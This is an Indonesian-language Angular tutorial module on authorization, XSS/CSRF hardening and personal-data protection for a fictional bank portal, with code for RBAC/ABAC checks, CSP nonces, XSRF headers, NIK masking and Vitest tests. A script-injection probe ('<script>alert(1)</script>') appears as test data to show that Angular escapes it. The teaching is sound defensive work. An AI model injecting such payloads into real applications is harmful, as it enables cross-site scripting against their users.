# Modul 14 · Otorisasi, XSS/CSRF Hardening & UU PDP

> **Track:** Angular (TypeScript 6 · Signals/Zoneless) · **Bagian III:** Production-ready · **Level:** Menengah · **Estimasi:** ±5 jam
> **Prasyarat:** Menguasai Angular Guards, DI `inject()`, dan Auth Session (Modul 04, 05, 13).

Modul ini membekali Anda membangun pertahanan berlapis pada aplikasi perbankan internal **FinCore Portal** (`*.fincore.test`): menggabungkan otorisasi [RBAC](../../../05-lampiran/glosarium.md#rbac) dan [ABAC](../../../05-lampiran/glosarium.md#abac) untuk aturan maker-checker `BR-01`, menutup celah [XSS](../../../05-lampiran/glosarium.md#xss) melalui security context Angular, `CSP_NONCE`, [CSP](../../../05-lampiran/glosarium.md#csp), dan [Trusted Types](../../../05-lampiran/glosarium.md#trusted-types), mengaktifkan proteksi [CSRF](../../../05-lampiran/glosarium.md#csrf) via `withXsrfConfiguration`, serta menerapkan prinsip perlindungan data pribadi [UU PDP](../../../05-lampiran/glosarium.md#uu-pdp) (`BR-04`) melalui masking NIK default dan alur audit pengungkapan data.

---

## Tujuan pembelajaran

Setelah menyelesaikan modul ini, Anda mampu:

1. Membedakan batas tanggung jawab kontrol akses [RBAC](../../../05-lampiran/glosarium.md#rbac) dan [ABAC](../../../05-lampiran/glosarium.md#abac) di sisi browser serta server, lalu mengimplementasikan aturan maker-checker `BR-01` melalui `RbacAbacService`, `CanMatchFn`, dan directive berbasis Signal.
2. Menjelaskan cara kerja security context dan auto-escaping template Angular untuk mencegah [XSS](../../../05-lampiran/glosarium.md#xss), serta mengonfigurasi `CSP_NONCE` dan [Trusted Types](../../../05-lampiran/glosarium.md#trusted-types) tanpa melonggarkan kebijakan [CSP](../../../05-lampiran/glosarium.md#csp) dengan `'unsafe-inline'`.
3. Mengonfigurasi proteksi [CSRF](../../../05-lampiran/glosarium.md#csrf) pada `HttpClient` modern menggunakan `withXsrfConfiguration` dan memvalidasi kontrak double-submit cookie untuk request mutasi.
4. Membuat simulasi masking NIK default dan validasi alasan pengungkapan PII (`BR-04`) menggunakan token [DI](../../../05-lampiran/glosarium.md#dependency-injection) `PII_AUDIT_CLOCK`, sanitasi karakter kontrol melalui `sanitizeReason`, dan field `recordedAtIso`, sekaligus merancang batas server-side yang wajib ditegakkan sesuai [UU 27/2022](https://peraturan.bpk.go.id/Details/229798/uu-no-27-tahun-2022).
5. Menguji aturan `BR-01`, perilaku auto-escaping DOM, penolakan alasan kosong, sanitasi karakter kontrol, serta helper keamanan murni dengan [Vitest](../../../05-lampiran/glosarium.md#vitest) pada lingkungan Angular 22 [Zoneless](../../../05-lampiran/glosarium.md#zoneless).
6. Mengaudit dan me-refactor pola legacy seperti class interceptor lama, `bypassSecurityTrustHtml`, serta `ErrorHandler` yang membocorkan NIK ke log.

---

## Konsep

### Masalah yang diselesaikan

Autentikasi di Modul 13 hanya menjawab *siapa yang sedang mengirim request ini?* Di operasional core banking FinCore Portal (`*.fincore.test`), risiko bisnis dan kepatuhan justru ditentukan oleh pertanyaan lanjutan: apakah petugas tersebut berhak menyetujui transaksi ini, apakah input nasabah bisa membajak sesi browser, apakah tab `evil.test` bisa memicu transfer diam-diam, dan bagaimana mencegah kebocoran NIK 16 digit?

Tanpa hardening berlapis, empat kegagalan klasik sering muncul bersamaan. Pertama, tombol persetujuan sekadar disembunyikan berdasarkan peran statis tanpa memeriksa pembuat transaksi maupun cabang, membuka celah self-approval. Kedua, catatan transfer di-render sebagai HTML mentah sehingga memicu stored [XSS](../../../05-lampiran/glosarium.md#xss). Ketiga, endpoint mutasi tidak memverifikasi token anti-[CSRF](../../../05-lampiran/glosarium.md#csrf). Keempat, NIK tampil terbuka dan ikut tertulis mentah ke console maupun observability log saat error terjadi.

Pada Angular 22 (Standalone, Signals, [Zoneless](../../../05-lampiran/glosarium.md#zoneless), `OnPush` default), kita menerapkan **defense in depth**: tidak ada satu kontrol pun yang berdiri sendiri. Guard UI membantu mencegah kesalahan operator, tetapi backend yang menetapkan akses final. Auto-escaping menahan injeksi script di template, sementara [CSP](../../../05-lampiran/glosarium.md#csp) berbasis nonce dan [Trusted Types](../../../05-lampiran/glosarium.md#trusted-types) menjadi jaring pengaman browser engine. Masking NIK mengurangi paparan visual, sedangkan otorisasi pengungkapan dan audit trail tetap wajib ditegakkan server-side sesuai [UU PDP](../../../05-lampiran/glosarium.md#uu-pdp).

### Model otorisasi RBAC dan ABAC untuk aturan BR-01

[RBAC](../../../05-lampiran/glosarium.md#rbac) hanya memeriksa peran statis (`MAKER` atau `CHECKER`). Pada FinCore Portal, aturan `BR-01` menuntut konteks dinamis ([ABAC](../../../05-lampiran/glosarium.md#abac)):

- Peran pengguna wajib `CHECKER` (**RBAC**).
- Identitas penyetuju tidak boleh sama dengan pembuat: `actor.userId !== tx.makerId` (**ABAC** anti self-approval).
- Kode cabang harus cocok: `actor.branchCode === tx.branchCode` (**ABAC** isolasi cabang).

Pemisahan ini krusial karena seorang `CHECKER` cabang `BDG-02` tetap dilarang menyetujui transfer cabang `JKT-01`, terutama untuk transaksi bernilai besar seperti `150000000` (integer Rupiah yang diformat via `Intl.NumberFormat('id-ID', ...)`):

```typescript
const formatRupiah = (amount: number): string =>
  new Intl.NumberFormat('id-ID', {
    style: 'currency',
    currency: 'IDR',
    maximumFractionDigits: 0,
  }).format(amount);

// Contoh tampilan aman untuk nominal transfer BR-01: "Rp150.000.000"
const labelNominal = formatRupiah(150_000_000);
```

Di Angular, pemeriksaan UI dibagi ke tiga lapis:

1. **`RbacAbacService`:** Menyimpan state aktor dalam Signal readonly agar perubahan sesi langsung memperbarui UI di mode [Zoneless](../../../05-lampiran/glosarium.md#zoneless). Method `canApproveTransfer(tx)` menjadi satu sumber kebenaran evaluasi `BR-01` di klien.
2. **Guard fungsional `CanMatchFn`:** `checkerPortalCanMatch` menolak pencocokan rute sebelum chunk JavaScript panel checker diunduh — lebih awal dibanding `CanActivateFn`, meski tetap bukan pengganti otorisasi server.
3. **Directive Signal `fcRequireRole`:** Memasang atribut `hidden` dan `aria-hidden="true"` saat peran tidak cocok sehingga elemen tidak bisa difokus keyboard maupun dibacakan screen reader (berbeda dari `opacity: 0`). Untuk menyembunyikan node sepenuhnya dari DOM beserta listener-nya, `@if` dapat dipakai sebagai alternatif.

```mermaid
flowchart LR
    A["Request Aksi Checker (PortalActor + PendingTx)"] --> B["RBAC: role === CHECKER"]
    B -->|"Gagal"| E["Tolak Akses (UI hidden / Guard / 403)"]
    B -->|"Lulus"| C["ABAC BR-01: userId !== makerId dan branchCode cocok"]
    C -->|"Gagal"| E
    C -->|"Lulus"| D["Kirim Mutasi + Header X-XSRF-TOKEN"]
    D --> F["Backend api.fincore.test: Validasi Ulang RBAC + ABAC + XSRF"]
```

Diagram di atas menekankan prinsip inti: klien memberi umpan balik cepat, tetapi keputusan final selalu diulang di backend `api.fincore.test`.

### Security context Angular, auto-escaping, dan DomSanitizer

[XSS](../../../05-lampiran/glosarium.md#xss) muncul ketika data tidak tepercaya dieksekusi sebagai kode (misalnya `<script>`, atribut `onerror`, atau URL `javascript:`). Angular melindungi aplikasi secara default dengan memetakan setiap binding ke **security context**:

- **HTML (`[innerHTML]`):** Dibersihkan otomatis oleh [DomSanitizer](../../../05-lampiran/glosarium.md#dom-sanitizer) dengan membuang `<script>` dan event handler.
- **Style:** Mencegah ekspresi CSS atau pemuatan resource berbahaya.
- **Script:** Tidak di-sanitize otomatis; nilai dinamis tidak tepercaya ditolak.
- **URL (`[href]`, `[src]`):** Skema berbahaya seperti `javascript:` dinetralkan menjadi `unsafe:javascript:`.
- **Resource URL (`<iframe [src]>`):** Ditolak kecuali ditandai aman secara eksplisit karena konten remote dapat mengeksekusi script.

Untuk keterangan transfer seperti `<script>alert(1)</script>Transfer kliring`, **interpolasi `{{ untrustedNote() }}`** adalah opsi teraman sekaligus tercepat. Ivy menuliskan nilai langsung sebagai text node DOM, bukan `innerHTML`, sehingga tag `<script>` hanya tampil sebagai teks mati. Hindari keluarga `bypassSecurityTrust*` pada data pengguna; gunakan hanya untuk konten statis tepercaya atau output parser allowlist yang telah diaudit agar setiap pengecualian mudah terdeteksi di code review dan SAST.

### CSP_NONCE dan Trusted Types tanpa unsafe-inline

Auto-escaping perlu dilengkapi [CSP](../../../05-lampiran/glosarium.md#csp) dan [Trusted Types](../../../05-lampiran/glosarium.md#trusted-types) sebagai benteng kedua di browser. Aplikasi Angular lama sering menambahkan `'unsafe-inline'` pada `style-src` agar `<style>` dinamis `ViewEncapsulation.Emulated` tidak diblokir. Praktik itu melemahkan perlindungan terhadap injeksi.

Dengan menyuntikkan token DI `CSP_NONCE` di `appConfig`, Angular otomatis menempelkan atribut `nonce` pada setiap elemen `<style>` dinamis sehingga header CSP cukup mengizinkan `script-src 'self' 'nonce-<nilai>'` dan `style-src 'self' 'nonce-<nilai>'` tanpa `'unsafe-inline'`. Di production, server wajib men-generate nonce acak kriptografis (CSPRNG) per-request; nilai `'fincore-m14-nonce'` di `kode/src/app/app.config.ts` hanyalah placeholder statis untuk demo dan test lokal.

Untuk DOM-based XSS pada kode imperative atau library eksternal, aktifkan dua directive CSP berikut:

- `require-trusted-types-for 'script'`: Memblokir penulisan string mentah ke sink berbahaya seperti `innerHTML` atau `eval`.
- `trusted-types angular`: Membatasi pembuatan policy hanya pada policy resmi Angular sehingga kompatibel tanpa membuka celah bagi script liar.

### Proteksi CSRF/XSRF pada HttpClient dan alur request mutasi

Serangan [CSRF](../../../05-lampiran/glosarium.md#csrf) memanfaatkan perilaku otomatis browser yang melampirkan cookie sesi ke `api.fincore.test` meski request dipicu oleh halaman `evil.test`. Hardening modern menggabungkan tiga lapis:

1. **Cookie sesi ketat:** `HttpOnly`, `Secure`, dan `SameSite=Lax` atau `SameSite=Strict` (Modul 13).
2. **Double-submit cookie:** Server mengirim cookie `XSRF-TOKEN` (tanpa `HttpOnly`, tetapi `Secure` dan dilindungi Same-Origin Policy sehingga tidak bisa dibaca `evil.test`).
3. **Header otomatis `HttpClient`:** `provideHttpClient(withFetch(), withXsrfConfiguration({ cookieName: 'XSRF-TOKEN', headerName: 'X-XSRF-TOKEN' }))` menyalin cookie tersebut ke header `X-XSRF-TOKEN` pada setiap request mutasi (`POST`, `PUT`, `DELETE`, `PATCH`) same-origin. Request lintas origin diblokir oleh [CORS](../../../05-lampiran/glosarium.md#cors) dan form HTML asing tidak dapat menyisipkan custom header.

Secara bawaan, Angular tidak menempelkan header XSRF pada request `GET`/`HEAD` maupun URL absolut lintas origin agar token tidak bocor ke domain lain. Di sisi backend, server wajib membandingkan cookie dan header secara constant-time (atau mengikat token ke sesi) dan mengembalikan `403 Forbidden` jika gagal.

### Perlindungan PII sesuai UU PDP (BR-04), PII_AUDIT_CLOCK, dan batas mock UI in-memory

Pemrosesan NIK 16 digit tunduk pada [UU 27/2022](https://peraturan.bpk.go.id/Details/229798/uu-no-27-tahun-2022) ([UU PDP](../../../05-lampiran/glosarium.md#uu-pdp)). Aturan `BR-04` di FinCore Portal menerapkan minimisasi paparan dan akuntabilitas akses: NIK tampil tersensor secara default (`3171********0001`), pengungkapan penuh wajib disertai alasan tertulis minimal 5 karakter yang telah dibersihkan dari karakter kontrol, dan setiap kejadian mencatat `cif`, `actorId`, `reason`, serta timestamp `recordedAtIso`.

Pada `kode/src/app/core/pii-audit.service.ts`, **`PiiAuditService` secara tegas adalah mock UI in-memory** untuk demonstrasi alur masking, validasi alasan, dan pencatatan timestamp di frontend — **bukan audit trail production**. Signal di memori browser hilang saat tab di-refresh, dapat dimanipulasi lewat DevTools, dan tidak bersifat tamper-evident maupun append-only.

```mermaid
flowchart TB
    U["Operator UI (Angular 22 Zoneless)"] -->|"1. Tampil default masked NIK"| M["Backend BFF / API api.fincore.test"]
    U -->|"2. Kirim request reveal + alasan"| M
    M -->|"3. Cek RBAC/ABAC + validasi alasan"| A["AuthZ Engine Server-Side"]
    A -->|"4. Tulis log immutable"| L["Audit Store Append-Only (WORM / SIEM)"]
    L -->|"5. Setelah sukses dicatat"| R["Kembalikan NIK penuh sementara (no-store)"]
    R --> U
```

Karena itu, **frontend masking saja tidak otomatis memenuhi seluruh kewajiban hukum UU PDP**. Otorisasi pengungkapan NIK serta persistensi audit trail append-only wajib ditegakkan server-side sebelum respons sensitif dikirim dengan header `Cache-Control: no-store`.

Meski berstatus mock UI in-memory, `PiiAuditService` menunjukkan dua pola production yang penting:

1. **Token DI `PII_AUDIT_CLOCK`:** Alih-alih memanggil `new Date().toISOString()` langsung di dalam method, service meng-inject `InjectionToken<() => string>` `PII_AUDIT_CLOCK`. Default factory menghasilkan ISO timestamp waktu nyata, sedangkan di unit test kita cukup meng-override provider tersebut agar `recordedAtIso` deterministik tanpa memodifikasi timer global.
2. **Sanitasi karakter kontrol via `sanitizeReason`:** Regex `CONTROL_CHAR_REGEX = /[\u0000-\u001F\u007F]/g` mengganti karakter kontrol (termasuk `\r`, `\n`, dan null byte `\u0000`) menjadi spasi lalu menjalankan `.trim()`. Langkah ini mencegah log injection (CRLF injection) agar satu input tidak dapat memalsukan baris entri audit baru di log teks atau SIEM.

### Legacy Bridge Note

Saat memigrasikan aplikasi Angular lama (`NgModule`, `Zone.js`) menuju Angular 22 (Standalone, Signals, [Zoneless](../../../05-lampiran/glosarium.md#zoneless)), prioritaskan audit pada lima pola legacy berikut:

- **Class interceptor lama (`HttpInterceptor` + `HTTP_INTERCEPTORS`):** Sering menempelkan token XSRF manual secara tidak aman ke domain eksternal. Ganti dengan `withXsrfConfiguration(...)` dan pakai functional interceptor (`HttpInterceptorFn`) hanya untuk kebutuhan lintas-fungsi seperti trace ID atau handling `401`.
- **`bypassSecurityTrustHtml`:** Hapus dari seluruh template catatan nasabah dan refactor ke interpolasi teks `{{ ... }}` atau sanitasi allowlist ketat.
- **Karma/Jasmine:** Migrasikan pengujian keamanan unit dan komponen ke `@angular/build:unit-test` berbasis [Vitest](../../../05-lampiran/glosarium.md#vitest) 5 agar eksekusi jauh lebih cepat di CI.
- **Protractor:** Ganti dengan [Playwright](../../../05-lampiran/glosarium.md#playwright) untuk memverifikasi header CSP, nihilnya error Trusted Types di console, dan penolakan self-approval di browser nyata.
- **`ErrorHandler` yang membocorkan PII:** Hindari mencetak objek error atau payload mentah ke console maupun telemetry; selalu lewatkan pesan melalui redaksi NIK 16 digit sebelum keluar dari browser.

---

## Praktik

Pada bagian ini, kita menelusuri satu per satu file nyata di folder `./kode/` agar Anda memahami bagaimana seluruh lapisan keamanan saling terhubung dalam proyek Angular 22 Zoneless yang bisa langsung di-build dan diuji.

### Langkah 1 · Konfigurasi `CSP_NONCE` dan XSRF di `app.config.ts`

Titik awal hardening global berada di `appConfig`. Kita mengaktifkan mode Zoneless dengan `provideZonelessChangeDetection()`, menyuntikkan token `CSP_NONCE` agar style dinamis Angular cocok dengan header CSP ketat, dan mengaktifkan `provideHttpClient` berbasis Fetch API lengkap dengan `withXsrfConfiguration`. Perhatikan bahwa nilai `'fincore-m14-nonce'` di bawah adalah placeholder demo statis untuk kode pendamping; pada deployment production nilai ini disuntikkan secara dinamis per-request oleh server atau reverse proxy.

```typescript
// File: src/app/app.config.ts
import {
  provideHttpClient,
  withFetch,
  withXsrfConfiguration,
} from '@angular/common/http';
import {
  type ApplicationConfig,
  CSP_NONCE,
  provideZonelessChangeDetection,
} from '@angular/core';

export const appConfig: ApplicationConfig = {
  providers: [
    provideZonelessChangeDetection(),
    { provide: CSP_NONCE, useValue: 'fincore-m14-nonce' },
    provideHttpClient(
      withFetch(),
      withXsrfConfiguration({
        cookieName: 'XSRF-TOKEN',
        headerName: 'X-XSRF-TOKEN',
      })
    ),
  ],
};
```

Menyertakan `withFetch()` memastikan Angular memakai Web Fetch API standar alih-alih `XMLHttpRequest` lawas, sekaligus selaras dengan kebijakan header browser modern dan pengujian berbasis mock modern.

### Langkah 2 · Implementasi RBAC + ABAC (`BR-01`) dan `CanMatchFn`

Selanjutnya kita melihat `RbacAbacService` dan guard fungsional `checkerPortalCanMatch`. State `actorSignal` dibuat privat sehingga komponen atau directive hanya dapat membaca snapshot reaktif melalui `actor = this.actorSignal.asReadonly()`. Perubahan aktor dilakukan secara terkendali lewat `setActor`, misalnya saat sesi diperbarui atau saat skenario pengujian mengganti peran.

```typescript
// File: src/app/core/rbac-abac.service.ts
import { Injectable, inject, signal } from '@angular/core';
import type { CanMatchFn } from '@angular/router';

export interface PortalActor {
  readonly userId: string;
  readonly role: 'MAKER' | 'CHECKER';
  readonly branchCode: string;
}

export interface PendingTx {
  readonly id: string;
  readonly makerId: string;
  readonly branchCode: string;
}

@Injectable({ providedIn: 'root' })
export class RbacAbacService {
  private readonly actorSignal = signal<PortalActor>({
    userId: 'CHK-01',
    role: 'CHECKER',
    branchCode: 'JKT-01',
  });

  readonly actor = this.actorSignal.asReadonly();

  setActor(actor: PortalActor): void {
    this.actorSignal.set(actor);
  }

  canApproveTransfer(tx: PendingTx): boolean {
    const actor = this.actorSignal();
    return (
      actor.role === 'CHECKER' &&
      actor.userId !== tx.makerId &&
      actor.branchCode === tx.branchCode
    );
  }
}

export const checkerPortalCanMatch: CanMatchFn = () => {
  return inject(RbacAbacService).actor().role === 'CHECKER';
};
```

Perhatikan tiga syarat konjungsi (`&&`) di `canApproveTransfer`: role harus `'CHECKER'`, `actor.userId !== tx.makerId` menutup celah self-approval `BR-01`, dan `actor.branchCode === tx.branchCode` menjaga isolasi antar-cabang. Adapun `checkerPortalCanMatch` memanfaatkan `inject()` di dalam functional guard tanpa perlu class boilerplate `implements CanMatch`.

### Langkah 3 · Directive berbasis Signal `HasPermissionDirective`

Untuk mengendalikan tampilan kontrol UI secara deklaratif dan tetap aksesibel, kita membuat standalone attribute directive `fcRequireRole`. Directive ini memanfaatkan Signal `input.required` dan `computed` agar evaluasi ulang hanya terjadi ketika `actor().role` atau input peran berubah.

```typescript
// File: src/app/shared/has-permission.directive.ts
import { Directive, computed, inject, input } from '@angular/core';
import { RbacAbacService } from '../core/rbac-abac.service';

@Directive({
  selector: '[fcRequireRole]',
  host: {
    '[attr.hidden]': 'isAllowed() ? null : ""',
    '[attr.aria-hidden]': 'isAllowed() ? null : "true"',
  },
})
export class HasPermissionDirective {
  private readonly rbac = inject(RbacAbacService);
  readonly fcRequireRole = input.required<'MAKER' | 'CHECKER'>();

  readonly isAllowed = computed(
    () => this.rbac.actor().role === this.fcRequireRole()
  );
}
```

Ketika `isAllowed()` bernilai `false`, Angular menulis atribut `hidden=""` dan `aria-hidden="true"` ke elemen host sehingga elemen hilang dari tampilan visual maupun accessibility tree. Saat `isAllowed()` bernilai `true`, Angular mengembalikan `null` sehingga kedua atribut tersebut dihapus bersih dari DOM.

### Langkah 4 · Mock UI in-memory `PiiAuditService` dengan `PII_AUDIT_CLOCK`

Ini adalah bagian paling penting untuk dipahami batasnya. **`PiiAuditService` di bawah ini adalah mock UI in-memory** untuk mendemonstrasikan alur masking NIK default (`BR-04`), pembersihan karakter kontrol, validasi alasan minimal 5 karakter, dan pencatatan waktu audit berbasis token DI `PII_AUDIT_CLOCK`. Layanan ini **bukan** mekanisme audit trail production; di production, otorisasi pengungkapan NIK serta penyimpanan log append-only wajib dilakukan oleh backend.

```typescript
// File: src/app/core/pii-audit.service.ts
import { InjectionToken, Injectable, inject, signal } from '@angular/core';

export const PII_AUDIT_CLOCK = new InjectionToken<() => string>(
  'PII_AUDIT_CLOCK',
  {
    providedIn: 'root',
    factory: () => () => new Date().toISOString(),
  }
);

export interface PiiRevealAuditEntry {
  readonly cif: string;
  readonly actorId: string;
  readonly reason: string;
  readonly recordedAtIso: string;
}

const CONTROL_CHAR_REGEX = /[\u0000-\u001F\u007F]/g;

/**
 * MOCK UI in-memory untuk demonstrasi alur alasan & pencatatan pengungkapan NIK (BR-04).
 * Di production, otorisasi pengungkapan NIK serta penyimpanan audit trail append-only
 * wajib dilakukan di backend (server-side) dan tidak boleh mengandalkan Signal browser.
 */
@Injectable({ providedIn: 'root' })
export class PiiAuditService {
  private readonly clock = inject(PII_AUDIT_CLOCK);
  private readonly auditLogSignal = signal<readonly PiiRevealAuditEntry[]>([]);
  readonly auditLog = this.auditLogSignal.asReadonly();

  maskNik(rawNik: string): string {
    const d = rawNik.replace(/\D/g, '');
    if (d.length < 8) return '****';
    return `${d.slice(0, 4)}${'*'.repeat(d.length - 8)}${d.slice(-4)}`;
  }

  sanitizeReason(rawReason: string): string {
    return rawReason.replace(CONTROL_CHAR_REGEX, ' ').trim();
  }

  revealNikWithAudit(
    cif: string,
    rawNik: string,
    actorId: string,
    reason: string
  ): string {
    const cleanReason = this.sanitizeReason(reason);
    if (cleanReason.length < 5) {
      throw new Error(
        'BR-04: Pengungkapan NIK penuh wajib disertai alasan audit minimal 5 karakter.'
      );
    }
    this.auditLogSignal.update((logs) => [
      ...logs,
      {
        cif,
        actorId,
        reason: cleanReason,
        recordedAtIso: this.clock(),
      },
    ]);
    return rawNik;
  }
}
```

Cermati detail halus pada `maskNik` dan `sanitizeReason`:

- `maskNik` menanggalkan semua karakter non-digit terlebih dahulu (`/\D/g`). Jika panjang digit kurang dari 8, fungsi mengembalikan `'****'` sebagai fallback aman (fail-closed) alih-alih membocorkan sebagian NIK yang terlalu pendek atau memicu `RangeError` pada `'*'.repeat(...)` bernilai negatif.
- `sanitizeReason` mengganti *setiap* karakter kontrol di rentang `/[\u0000-\u001F\u007F]/g` dengan satu spasi, lalu memangkas spasi di awal dan akhir. Oleh karena itu input `'Verifikasi\r\nKYC\u0000cabang'` berubah menjadi `'Verifikasi  KYC cabang'` — dua spasi di antara `Verifikasi` dan `KYC` berasal dari `\r` dan `\n` yang masing-masing dinetralkan menjadi spasi.
- `revealNikWithAudit` memperbarui `auditLogSignal` secara immutable memakai spread array dan mencatat `recordedAtIso: this.clock()` yang bersumber dari token `PII_AUDIT_CLOCK`.

### Langkah 5 · Merakit komponen root `AppComponent`

Komponen root memadukan masking NIK default, interpolasi teks aman untuk simulasi payload XSS `<script>alert(1)</script>Transfer kliring`, dan tombol yang dilindungi directive `fcRequireRole="CHECKER"`. Karena seluruh dependency memakai Signal dan `ChangeDetectionStrategy.OnPush`, komponen siap berjalan di mode Zoneless.

```typescript
// File: src/app/app.component.ts
import { ChangeDetectionStrategy, Component, inject, signal } from '@angular/core';
import { PiiAuditService } from './core/pii-audit.service';
import { HasPermissionDirective } from './shared/has-permission.directive';

@Component({
  selector: 'fc-root',
  imports: [HasPermissionDirective],
  changeDetection: ChangeDetectionStrategy.OnPush,
  template: `
    <main>
      <h1>FinCore M14 · RBAC/ABAC, XSS/CSRF &amp; UU PDP</h1>
      <p data-testid="masked-nik">{{ pii.maskNik('3171000000000001') }}</p>
      <p data-testid="safe-note">{{ untrustedNote() }}</p>
      <button type="button" fcRequireRole="CHECKER" data-testid="checker-btn">
        Panel Otorisasi Checker
      </button>
    </main>
  `,
})
export class AppComponent {
  readonly pii = inject(PiiAuditService);
  readonly untrustedNote = signal('<script>alert(1)</script>Transfer kliring');
}
```

### Langkah 6 · Memverifikasi dengan test Vitest (`app.component.spec.ts`)

Berbeda dari Karma/Jasmine lama, file spesifikasi ini memakai [Vitest](../../../05-lampiran/glosarium.md#vitest) 5 dengan `TestBed` yang dikonfigurasi Zoneless dan diberi provider `CSP_NONCE`. Satu test terpadu memastikan tiga kontrak inti sekaligus: penolakan self-approval `BR-01`, tidak terbentuknya node `<script>` di DOM, serta validasi alasan kosong, sanitasi karakter kontrol, dan format timestamp ISO 8601 `recordedAtIso`.

```typescript
// File: src/app/app.component.spec.ts
import { CSP_NONCE, provideZonelessChangeDetection } from '@angular/core';
import { TestBed } from '@angular/core/testing';
import { beforeEach, describe, expect, it } from 'vitest';
import { AppComponent } from './app.component';
import { PiiAuditService } from './core/pii-audit.service';
import { RbacAbacService } from './core/rbac-abac.service';

describe('Modul 14 · RBAC/ABAC BR-01, XSS Auto-Escape & UU PDP BR-04', () => {
  beforeEach(async () => {
    await TestBed.configureTestingModule({
      imports: [AppComponent],
      providers: [
        provideZonelessChangeDetection(),
        { provide: CSP_NONCE, useValue: 'fincore-test-nonce' },
      ],
    }).compileComponents();
  });

  it('menegakkan BR-01 ABAC, auto-escaping XSS, dan audit pengungkapan NIK BR-04', async () => {
    const fixture = TestBed.createComponent(AppComponent);
    const rbac = TestBed.inject(RbacAbacService);
    const pii = TestBed.inject(PiiAuditService);
    await fixture.whenStable();

    expect(
      rbac.canApproveTransfer({
        id: 'TX-1',
        makerId: 'CHK-01',
        branchCode: 'JKT-01',
      })
    ).toBe(false);
    expect(
      rbac.canApproveTransfer({
        id: 'TX-2',
        makerId: 'MKR-02',
        branchCode: 'JKT-01',
      })
    ).toBe(true);

    const noteEl = fixture.nativeElement.querySelector(
      '[data-testid="safe-note"]'
    );
    expect(noteEl?.querySelector('script')).toBeNull();
    expect(noteEl?.textContent).toContain('<script>alert(1)</script>');

    expect(() =>
      pii.revealNikWithAudit('CIF-1', '3171000000000001', 'CHK-01', '')
    ).toThrow(/BR-04/);
    expect(
      pii.revealNikWithAudit(
        'CIF-1',
        '3171000000000001',
        'CHK-01',
        'Verifikasi\r\nKYC\u0000cabang'
      )
    ).toBe('3171000000000001');
    expect(pii.auditLog()).toHaveLength(1);
    const entry = pii.auditLog()[0]!;
    expect(entry.reason).toBe('Verifikasi  KYC cabang');
    expect(entry.recordedAtIso).toMatch(/^\d{4}-\d{2}-\d{2}T/);
  });
});
```

Jika Anda ingin menguji `recordedAtIso` secara deterministik tanpa bergantung pada tanggal hari ini, cukup tambahkan `{ provide: PII_AUDIT_CLOCK, useValue: () => '2026-12-23T04:00:00.000Z' }` ke array `providers` pada `TestBed.configureTestingModule(...)`.

### Menjalankan dan menguji

Buka PowerShell di folder `kode/` modul ini, lalu jalankan instalasi dependency, unit test Vitest, dan skrip verifikasi lengkap `uji.ps1`:

```powershell
cd 03-angular\bagian-3-production-ready\14-otorisasi-xss-csrf-hardening-dan-uu-pdp\kode
pnpm install
pnpm test
pwsh -NoProfile -File .\uji.ps1
```

Skrip `uji.ps1` menjalankan 7 tahap verifikasi otomatis: pemeriksaan versi Node.js (>= 26) dan pnpm (>= 10), `ng build` + `tsc --noEmit` + `ng test` pada `kode/`, `typecheck` + Vitest pada `solusi/latihan-1..4/`, konsistensi komentar `File:` di baris pertama berkas sumber, absennya UTF-8 BOM maupun byte NUL, kelengkapan berkas wajib beserta `pnpm-lock.yaml`, serta keberadaan `CSP_NONCE` dan `withXsrfConfiguration` di `app.config.ts`. Keluaran yang diharapkan bila seluruh pemeriksaan lolos:

```text
=== Menguji Modul 14 Angular (RBAC/ABAC, XSS/CSRF & UU PDP) ===
LULUS  [1/7] Node.js v26.x.x dan pnpm 10.x.x
LULUS  [2/7] kode/ (ng build, tsc --noEmit & ng test Vitest)
LULUS  [3/7] solusi/latihan-1..4 (typecheck & Vitest)
LULUS  [4/7] Header File: di semua berkas kode
LULUS  [5/7] Bebas UTF-8 BOM dan byte NUL
LULUS  [6/7] Struktur kode/ & pnpm-lock.yaml lengkap
LULUS  [7/7] CSP_NONCE, XSRF, RBAC/ABAC BR-01 & UU PDP BR-04 terverifikasi
SEMUA LULUS (7/7 pemeriksaan Modul 14 Angular).
```

---

## Konvensi & best practice production

> [!IMPORTANT]
> **Di production:** Otorisasi RBAC/ABAC (`BR-01`), pengungkapan NIK penuh (`BR-04`), validasi token XSRF, serta persistensi audit trail append-only **wajib ditegakkan di backend (server-side)**. Frontend masking dan `PiiAuditService` in-memory tidak pernah boleh dianggap memenuhi seluruh kewajiban hukum [UU 27/2022](https://peraturan.bpk.go.id/Details/229798/uu-no-27-tahun-2022); setiap endpoint reveal PII harus mengirim `Cache-Control: no-store`, mencatat log immutable sebelum mengembalikan payload sensitif, dan diuji secara negatif (`403 Forbidden`) di server maupun lewat kontrak integrasi.

Ringkasan batas tanggung jawab antara klien Angular dan backend `api.fincore.test`:

| Lapisan kontrol | Peran frontend Angular 22 | Peran wajib backend / edge server |
| --- | --- | --- |
| Otorisasi `BR-01` | Evaluasi cepat via `RbacAbacService`, `CanMatchFn`, dan `fcRequireRole` untuk UX yang akurat. | Verifikasi ulang `role`, `userId !== makerId`, `branchCode`, serta batas nominal Rupiah sebelum transaksi berubah status. |
| XSS, CSP & Trusted Types | Gunakan interpolasi `{{ ... }}`, hindari `bypassSecurityTrust*`, dan pasang token `CSP_NONCE`. | Generate nonce acak kriptografis per-request, kirim header `Content-Security-Policy` tanpa `'unsafe-inline'`, dan aktifkan `require-trusted-types-for 'script'`. |
| Proteksi CSRF/XSRF | Konfigurasi `provideHttpClient(withFetch(), withXsrfConfiguration(...))` untuk request same-origin. | Setel cookie sesi `HttpOnly`, `Secure`, `SameSite=Lax/Strict`; verifikasi kecocokan `XSRF-TOKEN` dan `X-XSRF-TOKEN` secara constant-time untuk metode mutasi. |
| Privasi PII `BR-04` | Masking NIK default (`3171********0001`), sanitasi alasan via `sanitizeReason`, dan redaksi log di `ErrorHandler`. | Simpan audit trail append-only, pastikan enkripsi at rest & in transit, kirim `Cache-Control: no-store` untuk respons PII penuh, dan patuhi kewajiban [UU PDP](https://peraturan.bpk.go.id/Details/229798/uu-no-27-tahun-2022). |

Selain tabel di atas, terapkan kebiasaan operasional berikut pada setiap PR di repository FinCore Portal:

- **Zero-trust pada log & telemetry:** Tambahkan fungsi redaksi PII di global `ErrorHandler`, interceptor observability, dan serializer OpenTelemetry browser agar NIK, nomor kartu, token sesi, maupun query string sensitif tidak pernah meninggalkan perangkat petugas dalam bentuk plaintext.
